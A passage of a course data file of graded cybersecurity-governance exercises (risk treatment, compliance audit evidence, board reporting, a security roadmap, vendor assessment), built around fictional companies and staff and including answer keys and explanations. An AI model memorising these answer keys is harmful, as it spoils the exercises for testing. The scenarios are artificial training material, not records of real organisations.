          { id: "printer", label: "R-04: a Low score on an isolated guest network, fixing it costs more than any loss, and Lena Fox signs a recorded decision", cells: [{ id: "printer", column: "Treatment" }] },
          { id: "insure", label: "The part of a breach's financial cost Northwind could not absorb, covered by a cyber insurance policy", cells: [{ id: "insure", column: "Treatment" }] },
        ],
        options: [
          { id: "reduce", label: "Reduce" },
          { id: "accept", label: "Accept" },
          { id: "transfer", label: "Transfer" },
          { id: "avoid", label: "Avoid" },
        ],
        answer: { mfa: "reduce", ftp: "avoid", printer: "accept", insure: "transfer" },
        explanation:
          "Lesson 4: reduce adds or improves controls so likelihood or impact falls, avoid stops the activity that creates the risk (retiring a legacy system), accept is a recorded decision to live with a low risk, and transfer moves part of the financial impact to another party. Insurance transfers cost only, so responsibility and reputation stay with Northwind.",
      },
      {
        id: "decisions",
        kind: "multi",
        lesson: 4,
        prompt: "Tom suggests a few ways to finish the treatment column. Which are right? Choose all that apply.",
        options: [
          { id: "record", label: "Record any acceptance as a decision made by someone with authority, not by silence" },
          { id: "options", label: "For high risks, propose at least two options with cost and effect, and let the risk owner choose" },
          { id: "residual", label: "After treatment, estimate the residual risk and check it is within the risk appetite leadership has set" },
          { id: "review", label: "Review accepted risks on a schedule, because conditions change" },
          { id: "quiet", label: "Accept R-02 without telling Priya, because rolling out MFA is inconvenient" },
          { id: "insured", label: "Once the insurance policy is bought, mark R-01 as closed" },
        ],
        answer: ["record", "options", "residual", "review"],
        explanation:
          "Lesson 4: acceptance must be a recorded decision by someone with authority, high risks get options with cost and effect, residual risk is checked against appetite (and treated again if it is outside it), and accepted risks are reviewed. Accepting a risk because the fix is inconvenient, and buying insurance and assuming the problem is solved, are both mistakes the lesson warns about.",
      },
      {
        id: "register",
        kind: "multi",
        lesson: 5,
        prompt: "Priya will keep this register after you finish. Which are right for keeping it useful? Choose all that apply.",
        options: [
          { id: "fields", label: "Each entry has an ID, description, asset, owner, likelihood, impact, score, treatment and status, residual risk and a review date" },
          { id: "current", label: "Review it on a fixed schedule, and also after incidents, major changes, new suppliers and new threats" },
          { id: "links", label: "Link each entry to its evidence and work item, such as the ticket that implements the fix" },
          { id: "access", label: "Keep it in a shared, access-controlled place, because it describes our weaknesses" },
          { id: "once", label: "Build it once for the insurer and review it again at the next renewal" },
          { id: "wide", label: "Put the full register on the staff intranet so everyone can see every weakness" },
        ],
        answer: ["fields", "current", "links", "access"],
        explanation:
          "Lesson 5: a typical entry holds an ID, description, asset, owner, scores, treatment and status, residual risk and a review date. A register is useful only if it is current, linked to evidence and work items, and kept access-controlled. Building it once and never reviewing it, or sharing the whole thing widely, are the mistakes the lesson names.",
      },
      {
        id: "board",
        kind: "single",
        lesson: 5,
        prompt: "What should Priya take to the board?",
        options: [
          { id: "a", label: "The top risks sorted by score, a trend such as the percentage of critical patches overdue, and the decisions needed: approve funding, accept or reassign" },
          { id: "b", label: "The full register of every row, so nothing is hidden" },
          { id: "c", label: "Tom's scanner export, because it has the most detail" },
          { id: "d", label: "The register with no recommendations, so the board forms its own view" },
        ],
        answer: "a",
        explanation:
          "Lesson 5: boards want the top risks, trends and the decisions needed, not hundreds of rows. Sort by score, present the top ten with a key risk indicator, and ask for decisions. Presenting a register to leadership without recommendations is the mistake the lesson names, and technical teams, not the board, want the detail.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "compliance-and-regulations",
    slug: "prepare-for-a-compliance-audit",
    ticket: {
      id: "REQ-4064",
      title: "Prepare for a Compliance Audit",
      priority: "High",
      from: "Marcus Lee, Internal Auditor",
      request:
        "A customer wants proof of SOC 2 and PCI DSS compliance. Collect the evidence and list the gaps, so we know what to fix before the auditor arrives.",
      requirements: [
        "Use the evidence on this page: Marcus's note, the control list and the extract from the customer's questionnaire.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Marcus's note",
        kind: "email",
        body:
          "Subject: Customer audit in six weeks\n\nHi,\nOur biggest customer has asked for a SOC 2 Type 2 report and for proof that we meet PCI DSS, because we take card payments for the shop. I believe we are compliant because we passed our last security review. We also hold names and email addresses of EU customers. I have a control list from last year, but I am not sure it matches what we do today. Please tell me what to collect and where the gaps are.\nThanks, Marcus",
      },
      {
        id: "controls",
        title: "Control list (as written last year)",
        kind: "table",
        body:
          "Control | What it says | Latest evidence found\nAccess review | Quarterly review of user accounts | Spreadsheet dated 2025-09, none since\nMFA | Required on all admin access | Policy screenshot, no date or account shown; 2 legacy admins still use passwords\nLog retention | Logs kept 12 months | SIEM setting shows 90 days\nChange management | Every production change has an approved ticket | 300 tickets this period, 14 have no approval\nTraining | Security training for every new hire | Records for 40 of 43 new hires\nCard data | Payment page is hosted by the provider; no card numbers on our servers | Provider attestation, current",
      },
      {
        id: "questionnaire",
        title: "Customer questionnaire (extract)",
        kind: "email",
        body:
          "1. Provide your most recent SOC 2 report (Type 2 preferred) covering the security criteria.\n2. State which of your systems store, process or transmit cardholder data.\n3. Confirm how you would notify us and the regulator after a breach of EU personal data.\n4. Provide a sample of change tickets from the period, and the full list the sample is drawn from.",
      },
    ],
    parts: [
      {
        id: "notsecure",
        kind: "single",
        lesson: 1,
        prompt: "Marcus believes passing the last security review means the company is compliant and secure. What is the best response?",
        options: [
          { id: "a", label: "He is right: passing a review proves the company is secure and compliant with every framework" },
          { id: "b", label: "A pass is a point in time. Compliance means meeting the requirements that apply and being able to show it with evidence, and it is not the same as being secure" },
          { id: "c", label: "Compliance only matters during the weeks before an audit, so nothing needs recording now" },
          { id: "d", label: "The whole company should be treated as in scope for every framework" },
        ],
        answer: "b",
        explanation:
          "Lesson 1: a framework sets a baseline at a point in time. An organisation can pass an audit and still be breached, and compliance is about requirements plus evidence. Preparing only just before an audit, and treating everything as in scope, are the mistakes the lesson warns about.",
      },
      {
        id: "gdpr",
        kind: "table",
        lesson: 2,
        prompt: "Answer the GDPR part of the questionnaire. Choose the right fact for each question.",
        columns: ["Question", "Answer"],
        rows: [
          { id: "clock", label: "How long to tell the supervisory authority after becoming aware of a reportable breach?", cells: [{ id: "clock", column: "Answer" }] },
          { id: "start", label: "When does that clock start?", cells: [{ id: "start", column: "Answer" }] },
          { id: "map", label: "What must exist so access and erasure requests can be met?", cells: [{ id: "map", column: "Answer" }] },
        ],
        options: [
          { id: "h72", label: "72 hours" },
          { id: "d30", label: "30 days" },
          { id: "aware", label: "When the organisation becomes aware of the breach" },
          { id: "end", label: "When the investigation is finished" },
          { id: "ropa", label: "A record of what personal data is held, why, where and who can see it" },
        ],
        answer: { clock: "h72", start: "aware", map: "ropa" },
        explanation:
          "Lesson 2: Article 33 gives 72 hours from becoming aware, unless the breach is unlikely to risk people. Starting the clock at the end of the investigation is a common mistake, so record the time of awareness. A record of processing is what lets you find and honour a person's data.",
      },
      {
        id: "pci",
        kind: "multi",
        lesson: 3,
        prompt: "Which statements about PCI DSS are true for this company? Choose all that apply.",
        options: [
          { id: "any", label: "It applies because the company takes card payments, however small" },
          { id: "scope", label: "Using a hosted payment page keeps card numbers off our servers and reduces scope" },
          { id: "cvv", label: "The card security code must never be stored after authorisation" },
          { id: "law", label: "It is a law, so only a government regulator can enforce it" },
          { id: "justincase", label: "Keeping full card details for convenience is fine if the server is locked" },
        ],
        answer: ["any", "scope", "cvv"],
        explanation:
          "Lesson 3: PCI DSS is set by the card brands and enforced through the acquiring bank, not by law. Any merchant taking cards is in scope, reducing scope is the best control, and sensitive authentication data is never stored after authorisation. Keeping card data 'just in case' widens scope and breach impact.",
      },
      {
        id: "soc2",
        kind: "single",
        lesson: 4,
        prompt: "What should the company tell the customer about the report they asked for?",
        options: [
          { id: "a", label: "A SOC 2 report is a legal certification that covers every system we own" },
          { id: "b", label: "Type 1 and Type 2 are the same, so a one-day snapshot is enough" },
          { id: "c", label: "A SOC 2 Type 2 report is an independent attestation, over a period, of the systems and criteria we described; it is shared under an NDA" },
          { id: "d", label: "We can write the report ourselves and sign it" },
        ],
        answer: "c",
        explanation:
          "Lesson 4: SOC 2 is an attestation by an independent CPA firm, not a certification. Type 2 tests operation over a period, and the report covers only the described scope. Share it under a non-disclosure agreement.",
      },
      {
        id: "evidence",
        kind: "multi",
        lesson: 5,
        prompt: "Which of these are good audit evidence? Choose all that apply.",
        options: [
          { id: "export", label: "A timestamped export of the Domain Admins group from the directory, noting who ran it" },
          { id: "tickets", label: "The full list of 300 change tickets, plus the sample drawn from it" },
          { id: "folder", label: "A signed access-review sheet filed as CC6.2-access-review-2026-Q1" },
          { id: "shot", label: "An undated screenshot of the MFA policy with no account shown" },
          { id: "backdate", label: "An approval written now and dated to last quarter" },
        ],
        answer: ["export", "tickets", "folder"],
        explanation:
          "Lesson 5: good evidence is relevant, complete, dated and traceable to a source system, and the auditor samples from a population you can produce. A weak screenshot is a gap in evidence, and back-dating is an integrity problem that can turn a finding into something far worse.",
      },
      {
        id: "gaps",
        kind: "table",
        lesson: 5,
        prompt: "Compare the control list with what the evidence shows. Classify each control.",
        columns: ["Control", "Status"],
        rows: [
          { id: "access", label: "Quarterly access review", cells: [{ id: "access", column: "Status" }] },
          { id: "retention", label: "Log retention of 12 months", cells: [{ id: "retention", column: "Status" }] },
          { id: "training", label: "Security training for every new hire", cells: [{ id: "training", column: "Status" }] },
          { id: "card", label: "Hosted payment page, no card data on our servers", cells: [{ id: "card", column: "Status" }] },
        ],
        options: [
          { id: "noevid", label: "Control exists but evidence is missing for recent quarters" },
          { id: "failed", label: "Control failed: it does not meet the stated requirement" },
          { id: "partial", label: "Mostly met, with a small number of exceptions to fix" },
          { id: "ok", label: "Met, with current evidence" },
        ],
        answer: { access: "noevid", retention: "failed", training: "partial", card: "ok" },
        explanation:
          "Lesson 5: a gap is a requirement with no control, a control with no evidence, or a control that failed. Ninety days of logs against a twelve-month requirement is a failure. Three missing training records is a small exception to fix. Record every gap with an owner and a date rather than hiding it.",
      },
      {
        id: "map",
        kind: "table",
        lesson: 6,
        prompt: "The quarterly access review control is mapped to several frameworks. Choose the coverage for each, using the lesson's example.",
        columns: ["Framework", "Coverage"],
        rows: [
          { id: "soc", label: "SOC 2 logical access criteria", cells: [{ id: "soc", column: "Coverage" }] },
          { id: "hipaa", label: "HIPAA information access management, where the list of ePHI systems is missing", cells: [{ id: "hipaa", column: "Coverage" }] },
          { id: "pcir", label: "PCI DSS review of user accounts (cardholder systems only)", cells: [{ id: "pcir", column: "Coverage" }] },
        ],
        options: [
          { id: "full", label: "Full" },
          { id: "partial", label: "Partial" },
          { id: "none", label: "None" },
        ],
        answer: { soc: "full", hipaa: "partial", pcir: "full" },
        explanation:
          "Lesson 6: record coverage as full, partial or none, and note what is missing, here the ePHI system list. Mappings are rarely exact, and passing one framework does not prove another.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "security-communication-and-reporting",
    slug: "report-security-to-the-board",
    ticket: {
      id: "REQ-4067",
      title: "Report Security to the Board",
      priority: "Normal",
      from: "Helen Cho, Managing Director",
      request:
        "The board meets next week. Give them a short, honest view of our security position, with a few useful measures and answers to the questions they are likely to ask.",
      requirements: [
        "Use the evidence on this page: Helen's note, the numbers IT collected and the draft summary.",
        "Complete all seven parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Helen's note",
        kind: "email",
        body:
          "Subject: Board security update\n\nHi,\nI have ten minutes with the board on Thursday. Last time IT sent them eleven pages about firewalls and they asked nothing. This time I want them to understand where we stand and decide on one thing: whether to fund MFA for the two legacy systems. They will certainly ask whether we are secure. Please help me prepare something honest, not frightening.\nThanks, Helen",
      },
      {
        id: "numbers",
        title: "Numbers collected by IT (150 staff)",
        kind: "table",
        body:
          "Item | Value | Source\nEmails blocked this quarter | 2,100,000 | Mail gateway\nStaff accounts with MFA | 141 of 150 (94%); 9 on two legacy systems that cannot support it | Identity provider\nLaptops with all critical patches within 14 days | 91% (target 95%) | Endpoint management\nCritical vulnerabilities open more than 30 days | 4 (target 0), all on one legacy system | Scanner export\nMedian time to contain an incident | 3 hours (target under 4 hours) | Incident tickets\nLast backup restore test | Passed, 28 days ago | Backup log\nPhishing emails reaching inboxes per month | 12, then 9, then 5 over three months | Mail gateway",
      },
      {
        id: "draft",
        title: "Draft one-line summary (IT's version)",
        kind: "note",
        body:
          "\"Following the implementation of defence-in-depth, the SOC leveraged telemetry to remediate 4 CVEs on a legacy asset, and our stack is fully secure.\"",
      },
    ],
    parts: [
      {
        id: "audience",
        kind: "table",
        lesson: 1,
        prompt: "Match each version of the same finding to its audience. The finding is an unpatched, internet-facing server.",
        columns: ["Version", "Audience"],
        rows: [
          { id: "v1", label: "\"One customer-facing system is missing a critical fix. We need approval for a one-hour weekend window.\"", cells: [{ id: "v1", column: "Audience" }] },
          { id: "v2", label: "\"Web team: patch the server by Friday. Tell me if the window clashes with a release.\"", cells: [{ id: "v2", column: "Audience" }] },
          { id: "v3", label: "\"Server web-02 lacks the October update. Apply it, restart the service, re-scan to confirm.\"", cells: [{ id: "v3", column: "Audience" }] },
        ],
        options: [
          { id: "board", label: "The board" },
          { id: "manager", label: "A manager" },
          { id: "tech", label: "Technical staff" },
          { id: "all", label: "All staff" },
        ],
        answer: { v1: "board", v2: "manager", v3: "tech" },
        explanation:
          "Lesson 1: the same fact needs different words. The board needs impact and a decision, a manager needs the action and deadline, and technical staff need exact systems and steps. One report for everyone suits nobody.",
      },
      {
        id: "metrics",
        kind: "multi",
        lesson: 2,
        prompt: "Helen wants five measures for the board. Which five from the IT list are the best choices?",
        options: [
          { id: "mfa", label: "MFA coverage: 94% of accounts, target 100%" },
          { id: "patch", label: "Patch currency: 91% within 14 days, target 95%" },
          { id: "crit", label: "Critical vulnerabilities open more than 30 days: 4, target 0" },
          { id: "contain", label: "Median time to contain an incident: 3 hours, target under 4" },
          { id: "restore", label: "Last backup restore test: passed, 28 days ago" },
          { id: "blocked", label: "Emails blocked this quarter: 2,100,000" },
        ],
        answer: ["mfa", "patch", "crit", "contain", "restore"],
        explanation:
          "Lesson 2: boards need outcome measures tied to a goal, with a target and a clear definition. A raw count of blocked emails is an activity or vanity metric: it has no target and does not change any decision. The phishing trend is also useful, but five measures are enough.",
      },
      {
        id: "honest",
        kind: "single",
        lesson: 2,
        prompt: "MFA coverage is 94%, and every one of the nine missing accounts is on a legacy system. How should the report show it?",
        options: [
          { id: "a", label: "Show 94%, name the worst group (two legacy systems), and say what is planned" },
          { id: "b", label: "Show only the average and colour it green, because 94% is high" },
          { id: "c", label: "Leave the measure out until it reaches 100%" },
          { id: "d", label: "Change the definition to count only accounts on modern systems, which gives 100%" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: show bad numbers honestly and show the worst group as well as the average. A metric that always looks green is probably measuring the wrong thing, and changing a definition between reports breaks trends.",
      },
      {
        id: "dash",
        kind: "multi",
        lesson: 4,
        prompt: "Which design choices suit the one-page board dashboard? Choose all that apply.",
        options: [
          { id: "target", label: "Show the target next to each current value" },
          { id: "trend", label: "Show a three-month trend, with units, time range and data source labelled" },
          { id: "words", label: "Add words such as 'On target' or 'Overdue', not just red or green" },
          { id: "all", label: "Include every chart the tool can produce, so nothing is hidden" },
          { id: "axis", label: "Start the chart axis at a high value so small changes look dramatic" },
        ],
        answer: ["target", "trend", "words"],
        explanation:
          "Lesson 4: make the target visible, label units, range and source, and never rely on colour alone, because some readers cannot tell the colours apart. Too many charts and exaggerated axes are the mistakes the lesson names.",
      },
      {
        id: "summary",
        kind: "single",
        lesson: 3,
        prompt: "IT's draft one-liner is shown in the evidence. Which rewrite is best for a board that must decide on funding?",
        options: [
          { id: "a", label: "\"We are fully secure, so no further action is needed.\"" },
          { id: "b", label: "\"Nine staff accounts on two legacy systems cannot use MFA, and four serious vulnerabilities on one of them are overdue. We are asking you to fund its replacement.\"" },
          { id: "c", label: "\"Our SIEM correlated telemetry from the EDR to remediate four CVEs.\"" },
          { id: "d", label: "\"The previous IT manager neglected the legacy system, which is why we are exposed.\"" },
        ],
        answer: "b",
        explanation:
          "Lessons 1 and 3: lead with the conclusion in plain language, give numbers, separate facts from assessments and ask for the decision. Claiming 'fully secure' cannot be proved, jargon hides the point, and naming a person breaks the blameless approach.",
      },
      {
        id: "qa",
        kind: "table",
        lesson: 5,
        prompt: "Choose the best response to each question a board member might ask.",
        columns: ["Question", "Best response"],
        rows: [
          { id: "secure", label: "\"Are we secure?\"", cells: [{ id: "secure", column: "Best response" }] },
          { id: "mfa100", label: "\"Why is MFA not at 100%?\"", cells: [{ id: "mfa100", column: "Best response" }] },
          { id: "compare", label: "\"How many staff were affected by the attack in the news?\" (IT has no data)", cells: [{ id: "compare", column: "Best response" }] },
        ],
        options: [
          { id: "measure", label: "No organisation can promise that. Here is what we measure, where we are strong, where the gaps are and what we are doing" },
          { id: "legacy", label: "Two legacy systems cannot support it. Replacement is scheduled and compensating controls are in place" },
          { id: "unknown", label: "I do not know yet. I will find out and reply by Friday" },
          { id: "yes", label: "Yes, we are secure" },
          { id: "guess", label: "Probably about fifty, I think" },
        ],
        answer: { secure: "measure", mfa100: "legacy", compare: "unknown" },
        explanation:
          "Lesson 5: avoid claiming 'we are secure', answer from facts, and say 'I do not know yet' with a date rather than guessing. A confident guess costs you credibility the next time.",
      },
      {
        id: "exec",
        kind: "order",
        lesson: 6,
        prompt: "Put the sections of the one-page executive incident summary in the order the lesson recommends.",
        items: [
          { id: "next", label: "Next update: the exact time" },
          { id: "decide", label: "Decision needed, with options, a recommendation and a deadline" },
          { id: "head", label: "Headline: the situation and its status" },
          { id: "known", label: "What we know and what we do not know yet" },
          { id: "legal", label: "Legal and regulatory position" },
          { id: "impact", label: "Business impact in plain terms" },
          { id: "done", label: "What we have done and what happens next" },
        ],
        answer: ["head", "impact", "known", "done", "decide", "legal", "next"],
        explanation:
          "Lesson 6: a fixed structure puts the most important thing first, keeps uncertainty visible, and ends with the decision, the notification position and the time of the next update. A summary with no ask is only a news bulletin.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "security-program-leadership-and-metrics",
    slug: "build-a-three-year-security-roadmap",
    ticket: {
      id: "REQ-4083",
      title: "Build a Three-Year Security Roadmap",
      priority: "Normal",
      from: "Helen Cho, Managing Director",
      request:
        "You are our first CISO. Assess where we are, choose what to do first, justify the first year's spending and tell us how the board will know it is working.",
      requirements: [
        "Use the evidence on this page: Helen's note, the maturity self-assessment, the candidate initiatives and the on-call figures.",
        "Complete all ten parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Helen's note",
        kind: "email",
        body:
          "Subject: Your first plan\n\nHi,\nWe are a 400-person retailer. The board meets in six weeks and wants a three-year plan with the first year costed. The budget for year one is 150,000 and I can find a little more if the case is good. Two of our customers now ask for evidence of our security practices in their contracts. Please be straight with me about where we are and what you would do first. I would also like to hear how the team is coping, because two analysts have said they are tired.\nThanks, Helen",
      },
      {
        id: "maturity",
        title: "Maturity self-assessment (draft)",
        kind: "table",
        body:
          "Area | Self-rating | Evidence\nLogging | Managed | All servers send to the SIEM; coverage and alert volumes are reported every month\nIncident response | Managed | A written plan exists; it has never been tested\nVendor risk | Defined | No vendor has ever been reviewed\nScale used: Ad hoc, Defined, Managed, Optimised",
      },
      {
        id: "initiatives",
        title: "Candidate initiatives",
        kind: "table",
        body:
          "Initiative | Estimated cost | What it addresses | Needs first\nMFA for all remote access | 15,000 | Stolen passwords on VPN and email, a likely and serious risk | Nothing\nCentral logging for firewalls and laptops | 40,000 | Blind spots when investigating | Nothing\nDetection rules and tuning | 20,000 | Slow detection of attacks | Central logging\nAutomated phishing response (SOAR) | 60,000 | Analyst workload | A written, tested response process\nTested offline backups | 30,000 | Ransomware recovery | Nothing",
      },
      {
        id: "oncall",
        title: "On-call figures for last month",
        kind: "table",
        body:
          "Metric | This month | Target\nPages outside working hours per person | 14 | under 10\nAlerts closed as false positive | 62% | under 40%\nHandover notes completed | 90% | 100%\nOvertime hours per analyst | 11 | under 8",
      },
    ],
    parts: [
      {
        id: "order-of-work",
        kind: "single",
        lesson: 1,
        prompt: "Helen asks how you will decide what goes first. Which approach matches good practice?",
        options: [
          { id: "a", label: "Rank initiatives by the risk they remove for the effort, and respect what each one depends on" },
          { id: "b", label: "Start with the most expensive tool, because it will do the most" },
          { id: "c", label: "Do whatever the loudest executive asks for first" },
          { id: "d", label: "Put everything in year one so nothing is left out" },
        ],
        answer: "a",
        explanation:
          "Lesson 1: prioritise by risk reduction per unit of effort and respect dependencies. Cost and volume are not a measure of value, and promising everything at once is how a plan loses trust when dates slip.",
      },
      {
        id: "build-steps",
        kind: "order",
        lesson: 1,
        prompt: "Put the steps of building the roadmap in order.",
        items: [
          { id: "review", label: "Review the plan each quarter and say openly what moved and why" },
          { id: "owner", label: "Give each initiative an owner, an outcome you can check, a cost and a date" },
          { id: "inputs", label: "Gather the current state, the risks that matter and the constraints" },
          { id: "sequence", label: "Rank the initiatives and order them by their dependencies, leaving slack" },
        ],
        answer: ["inputs", "sequence", "owner", "review"],
        explanation:
          "Lesson 1: start from the three inputs (current state, risks and constraints), then rank and sequence, then make every initiative concrete, and treat the roadmap as a living document reviewed each quarter.",
      },
      {
        id: "sequence",
        kind: "table",
        lesson: 1,
        prompt: "Place each initiative on the roadmap, using the table of candidate initiatives.",
        columns: ["Initiative", "Where it goes"],
        rows: [
          { id: "mfa", label: "MFA for all remote access", cells: [{ id: "mfa", column: "Where it goes" }] },
          { id: "logging", label: "Central logging for firewalls and laptops", cells: [{ id: "logging", column: "Where it goes" }] },
          { id: "detect", label: "Detection rules and tuning", cells: [{ id: "detect", column: "Where it goes" }] },
          { id: "soar", label: "Automated phishing response (SOAR)", cells: [{ id: "soar", column: "Where it goes" }] },
        ],
        options: [
          { id: "quick", label: "Quarter 1: a quick win" },
          { id: "foundation", label: "Year 1 foundation: start now and finish within months" },
          { id: "after", label: "Later in year 1, after the logging it depends on is in place" },
          { id: "later", label: "Year 2 or 3, after the response process is written down and tested" },
          { id: "drop", label: "Leave it off the roadmap" },
        ],
        answer: { mfa: "quick", logging: "foundation", detect: "after", soar: "later" },
        explanation:
          "Lesson 1: cheap controls that close a likely, serious gap go first. You cannot tune detections before the logs arrive, or automate a response before the process exists, so those wait for what they depend on.",
      },
      {
        id: "options",
        kind: "single",
        lesson: 2,
        prompt: "You want to ask for a managed detection service. How should the business case present the choices?",
        options: [
          { id: "a", label: "Offer options, including doing nothing, with cost and what each leaves uncovered, and recommend one" },
          { id: "b", label: "Present only the service you want, so the board is not confused" },
          { id: "c", label: "Present the service and two options you know the board will reject" },
          { id: "d", label: "Show only the purchase price, since running costs vary" },
        ],
        answer: "a",
        explanation:
          "Lesson 2: a business case compares options, including a minimum and a recommended version and doing nothing, and states what each leaves uncovered. Hiding the alternatives or the running cost costs you the finance team's trust.",
      },
      {
        id: "case",
        kind: "multi",
        lesson: 2,
        prompt: "Which items belong in the business case? Choose all that apply.",
        options: [
          { id: "problem", label: "The problem, in the business's terms, with your own incident history as evidence" },
          { id: "costs", label: "One-off cost and running cost, including the staff time to operate the tool, over three years" },
          { id: "assump", label: "The assumptions behind any estimate of loss, named as estimates" },
          { id: "benefit", label: "The benefit: risk reduced, and the contract requirements it helps meet" },
          { id: "stat", label: "A dramatic statistic with no source, to show urgency" },
          { id: "fear", label: "A warning that the company will certainly be breached this year if the request is refused" },
        ],
        answer: ["problem", "costs", "assump", "benefit"],
        explanation:
          "Lesson 2: use evidence, show the whole cost and name your assumptions. Never invent statistics, and fear without evidence is noticed by executives and weakens the case.",
      },
      {
        id: "ratings",
        kind: "table",
        lesson: 3,
        prompt: "Choose the rating the evidence supports for each area in the self-assessment.",
        columns: ["Area", "Rating the evidence supports"],
        rows: [
          { id: "r-log", label: "Logging: all servers send to the SIEM; coverage and alerts reported monthly", cells: [{ id: "r-log", column: "Rating the evidence supports" }] },
          { id: "r-ir", label: "Incident response: written plan, never tested", cells: [{ id: "r-ir", column: "Rating the evidence supports" }] },
          { id: "r-vendor", label: "Vendor risk: no vendor has ever been reviewed", cells: [{ id: "r-vendor", column: "Rating the evidence supports" }] },
        ],
        options: [
          { id: "adhoc", label: "Ad hoc" },
          { id: "defined", label: "Defined" },
          { id: "managed", label: "Managed" },
          { id: "optimised", label: "Optimised" },
        ],
        answer: { "r-log": "managed", "r-ir": "defined", "r-vendor": "adhoc" },
        explanation:
          "Lesson 3: rate honestly and with evidence. A written plan makes incident response defined, not managed, until it is tested and measured. A policy or an intention is not a control that operates: with no reviews done, vendor risk is ad hoc. Logging has measurements behind it, so managed is supported.",
      },
      {
        id: "metrics",
        kind: "multi",
        lesson: 3,
        prompt: "Which measures should you report each quarter to show progress? Choose all that apply.",
        options: [
          { id: "coverage", label: "Coverage: the percentage of devices with endpoint detection" },
          { id: "speed", label: "Speed: the time to detect and respond, as a trend" },
          { id: "hygiene", label: "Hygiene: the share of critical patches applied within policy" },
          { id: "incidents", label: "Outcomes: incidents by severity" },
          { id: "tools", label: "The number of security tools bought" },
          { id: "rescored", label: "A new score from a scoring method changed this year, compared with last year's" },
        ],
        answer: ["coverage", "speed", "hygiene", "incidents"],
        explanation:
          "Lesson 3: a few consistent measures of coverage, speed, hygiene and outcomes, reported as trends. Buying tools is not an outcome, and changing the scoring method then claiming progress is one of the mistakes the lesson warns about.",
      },
      {
        id: "oncall",
        kind: "multi",
        lesson: 4,
        prompt: "The on-call figures are over target on three measures. What should you do? Choose all that apply.",
        options: [
          { id: "tune", label: "Tune or retire the noisy rules that produce false positives" },
          { id: "rota", label: "Share the rota fairly, limit how often one person is on call and give time off after a night incident" },
          { id: "handover", label: "Make written handover notes part of the routine" },
          { id: "review", label: "Hold blameless reviews after incidents and ask the team what they are hearing" },
          { id: "endure", label: "Tell the team to endure it until the roadmap is finished" },
          { id: "hero", label: "Reward the people who fix pages at 3 a.m." },
        ],
        answer: ["tune", "rota", "handover", "review"],
        explanation:
          "Lesson 4: fix the cause of alert fatigue instead of asking people to endure it, keep the rota fair, and use handovers and blameless reviews. Rewarding heroics hides the problem that caused the page.",
      },
      {
        id: "board",
        kind: "multi",
        lesson: 5,
        prompt: "What goes in the one-page quarterly update for the board? Choose all that apply.",
        options: [
          { id: "risks", label: "The top risks, in plain language" },
          { id: "trend", label: "The trend of the key measures, with what they mean" },
          { id: "major", label: "Major incidents and what was done about them" },
          { id: "progress", label: "Roadmap progress, including what moved and why, and the decisions you need" },
          { id: "raw", label: "Raw alert counts from the SIEM with no explanation" },
          { id: "certain", label: "A confident coverage figure, even where the remainder is still being checked" },
        ],
        answer: ["risks", "trend", "major", "progress"],
        explanation:
          "Lesson 5: give the board a short, regular, plain-language report of risks, trends, incidents, progress and decisions. Be candid about uncertainty: saying a figure is still being verified earns more trust than a confident wrong one.",
      },
      {
        id: "audit",
        kind: "single",
        lesson: 5,
        prompt: "Internal audit finds that incident response has never been tested. How should you respond?",
        options: [
          { id: "a", label: "Accept the finding, agree a fix with an owner and a date, and track it; the tabletop exercise is already on the roadmap" },
          { id: "b", label: "Argue that the written plan is enough" },
          { id: "c", label: "Ask the auditor to leave the finding out of the report" },
          { id: "d", label: "Wait until a real incident to find out whether the plan works" },
        ],
        answer: "a",
        explanation:
          "Lesson 5: treat auditors as partners, never hide a weakness, and answer each finding with an owner and a date. Arguing with a finding instead of agreeing a fix is a mistake the lesson names.",
      },
    ],
  },
  {
    path: "cybersecurity",
    module: "third-party-and-vendor-risk",
    slug: "assess-a-new-vendor",
    ticket: {
      id: "REQ-4181",
      title: "Assess a New Vendor",
      priority: "Normal",
      from: "Priya Nair, Head of People",
      request:
        "We want to move payroll to Brightwell Payroll. They will hold names, addresses, bank details and national identifiers for all 400 staff. Please assess their security before we sign, and tell us what to ask for and how to limit what they can reach.",
      requirements: [
        "Use the evidence on this page: Priya's note, Brightwell's questionnaire answers, the audit report summary and the draft access request.",
        "Complete all nine parts. A part counts only when your answer is correct; you can try again as often as you like.",
      ],
    },
    evidence: [
      {
        id: "note",
        title: "Priya's note",
        kind: "email",
        body:
          "Subject: Brightwell Payroll\n\nHi,\nBrightwell is cheaper than our current provider and the demo went well. Their sales team says they are very secure and a well-known name. They would like a support login to our HR system so they can help with the first import. Legal wants to sign in two weeks. Our own deadline to tell the regulator about a breach of staff data is 72 hours.",
      },
      {
        id: "answers",
        title: "Brightwell questionnaire answers",
        kind: "table",
        body:
          "Question | Brightwell's answer\nCurrent SOC 2 Type II or ISO 27001 for the payroll service? | Yes, SOC 2 Type II report available on request\nMFA enforced for staff and customer users? | Yes for staff; optional for customers\nData encrypted in transit and at rest? | Yes\nWhere is data stored and who are the subprocessors? | EU data centres; a hosting subprocessor and a print-and-post subprocessor\nHow quickly will you tell us about a breach? | Without undue delay\nData return and deletion at the end? | Data can be exported; deleted on request",
      },
      {
        id: "report",
        title: "SOC 2 report summary",
        kind: "note",
        body:
          "Type: Type II\nPeriod covered: 14 months ago to 2 months ago\nScope: Brightwell Payroll Classic (the older product)\nAuditor opinion: Unqualified, with two exceptions noted on access reviews\nUser controls: the customer must manage its own user accounts and remove leavers.\nThe product we plan to use is Brightwell Payroll Cloud, launched five months ago.",
      },
      {
        id: "access",
        title: "Draft access request from Brightwell",
        kind: "table",
        body:
          "Item | Brightwell asks for\nAccount | One shared login, 'brightwell-support'\nMFA | Not available on the shared login\nAccess | Standing VPN into the office network\nRights | Administrator on the HR system\nDuration | Until further notice",
      },
    ],
    parts: [
      {
        id: "why",
        kind: "single",
        lesson: 1,
        prompt: "Priya says Brightwell is a well-known name, so it must be secure. What is the right response?",
        options: [
          { id: "a", label: "A vendor that holds your staff data extends your attack surface whatever its reputation; assess it and keep your own accountability" },
          { id: "b", label: "Accept it, because a breach at the vendor would be the vendor's problem, not ours" },
